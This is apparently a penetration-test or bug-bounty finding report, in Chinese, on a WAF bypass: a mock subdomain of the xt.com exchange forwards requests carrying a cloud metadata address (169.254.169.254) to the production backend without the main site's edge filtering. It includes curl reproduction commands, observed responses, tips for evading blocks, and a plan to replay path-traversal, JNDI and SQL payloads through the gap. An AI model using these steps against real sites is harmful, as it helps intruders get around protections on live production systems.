# fapp-mock.xt.com 边缘规则未同步 → 查询串私网/元数据地址可绕过主站 CloudFront WAF

来源：task#24 / finding_id=442（vuln_class=logic，severity=low，finding_checks.verdict=verified，findings.status=confirmed）
日期：2026-11-18
入口：https://fapp-mock.xt.com/uaapi/user/public/user/ip-limit/check-v2

## 1. 结构

```
www.xt.com        ──CloudFront 分发 A（带 WAF 规则：查询串含私网/元数据地址 → 403）
fapp-mock.xt.com  ──CloudFront 分发 B（无该规则）──┐
                                                    ├─→ 同一生产后端
                          /uaapi /sapi /fapi /exapi /acapi 反代
```

模拟盘主机 fapp-mock 并不是独立环境，它把 /uaapi /sapi /fapi /exapi /acapi 反代到与主站同源的生产后端；
但两条 CloudFront 分发只共享了"无 WAF"，没有同步"私网地址查询串"这条规则。

## 2. 前置条件

- 无需任何凭据（匿名只读 GET）。
- 直连，本机有系统代理/TUN 时必须 `--noproxy '*'`。
- 已知主站挂边缘拦截（先拿 403 + 固定字节作基线）。

## 3. 复现步骤（Windows Git Bash / Linux 均可）

```bash
UA="$ARTEX_UA"          # 固定一个浏览器 UA，全程不变
P='/uaapi/user/public/user/ip-limit/check-v2?ip=http://169.254.169.254/latest/meta-data/'

# ① 主站基线：期望 403 + 919B CloudFront "Request blocked"
curl -s --noproxy '*' -A "$UA" -H 'Accept: application/json' \
     -o /tmp/waf.html -w 'www  %{http_code} len=%{size_download}\n' "https://www.xt.com$P"

# ② 同一 URL 换 mock 主机：期望 200 + 业务 JSON
curl -s --noproxy '*' -A "$UA" -H 'Accept: application/json' \
     -o /tmp/mock.json -w 'mock %{http_code} len=%{size_download}\n' "https://fapp-mock.xt.com$P"

# ③ 阴性对照：参数换随机值，两边都应 200
Q='/uaapi/user/public/user/ip-limit/check-v2?ip=zzq-random-control'
curl -s --noproxy '*' -A "$UA" -o /dev/null -w 'www-ctrl  %{http_code} len=%{size_download}\n' "https://www.xt.com$Q"
curl -s --noproxy '*' -A "$UA" -o /dev/null -w 'mock-ctrl %{http_code} len=%{size_download}\n' "https://fapp-mock.xt.com$Q"

# ④ 同后端确认：同一业务只读接口，两边取回的实体 ID 必须一致
L='/sapi/v4/account/public/copy-trade/leader-list-v2?page=1&size=2'
curl -s --noproxy '*' -A "$UA" "https://www.xt.com$L"       | head -c 400
curl -s --noproxy '*' -A "$UA" "https://fapp-mock.xt.com$L" | head -c 400
```

### 实测回显

① 主站：

```
HTTP 403 len=919
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01 Transitional//EN" ... <TITLE>ERROR ...   （CloudFront "Request blocked"）
```

② mock：

```
HTTP 200 len=178
{"code":200,"msg":"Success.","msgInfo":{"template":"Success.","args":null,"code":null},
 "data":{"ip":"54.179.41.227","limit":false,"ipAddressName":"Singapore","countryCode":"SG"}}
```

③ 阴性对照：

```
www.xt.com  → HTTP 200 len=207  {"code":200,...,"data":{"ip":"213.165.37.239",...}}
fapp-mock   → HTTP 200 len=178  {"code":200,...,"data":{"ip":"54.179.41.227",...}}
```

④ 同后端证据（/sapi copy-trade）：

```
www.xt.com 与 fapp-mock.xt.com 的 items[0] 均为
accountId=4612535446598197798, aid=8952712724753, avatar 同一 URL
```

## 4. 判据汇总

| # | 条件 | 说明 |
|---|---|---|
| 1 | 主站返回 403 + 固定字节（本例 919B）CloudFront 拦截页 | 证明规则在边缘，不是后端 403 |
| 2 | 同 URL/同 UA 仅换 Host 后返回 200 + 应用 JSON | 规则在该分发上不存在 |
| 3 | 随机值对照两边均 200 | 排除"一边整体拒绝 / 一边整体放行"造成的假差异 |
| 4 | 两个 Host 上的业务只读接口返回同一实体 ID | 证明反代到同一生产后端，绕过有意义 |

## 5. 影响与边界（如实）

- 成立：主站被"查询串含私网/元数据地址"规则拦截的请求，可改经 fapp-mock 投递到生产后端。
- 未成立的部分：命中的 `ip-limit/check-v2` 端点**忽略 ip 参数**，只回显调用方出口 IP，没有把参数用于服务端取址。
  因此本条只证明"边缘规则缺口 + 备用投递通道"，**不是 SSRF**，维持 low。
- 后续动作：沿该通道回放此前在主站被拦的其它载荷类别（路径穿越、JNDI、SQL 关键字、../../ 等），
  寻找真正消费这些参数的后端 sink；找不到就保持 low，不要升级。

## 6. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 两边都 403 | 该子域也挂了同套规则；换其它子域（app/h5/test/beta）或回到源站直连路线 |
| 两边都 200 | 主站对该路径/该参数本来就不拦；换更明确的私网/元数据字面量再试 |
| mock 返回 200 但是静态壳/404 页 | 打到了前端路由而非反代前缀；换 /uaapi /sapi /fapi /exapi /acapi 之一 |
| mock 返回其它环境的数据，实体 ID 与主站不同 | 该子域是独立环境，不构成"绕过主站 WAF"，最多算新资产 |
| 000 / 空响应 / 502 | 没加 `--noproxy '*'`，请求被本地代理截走 |
| 403 字节数每次不同 | 不是同一条规则，别拿长度做判据，改用响应体特征 |

## 7. 同族参考

- KB 9210：AWS Amplify 分支域名绕过主 CloudFront WAF（403/919B → 200/628B），判据结构一致，可直接借其关键字矩阵。
- 常见变体：Amplify 分支域、mock/test 环境域、独立 CloudFront 分发的 API 子域、CDN 源站直连。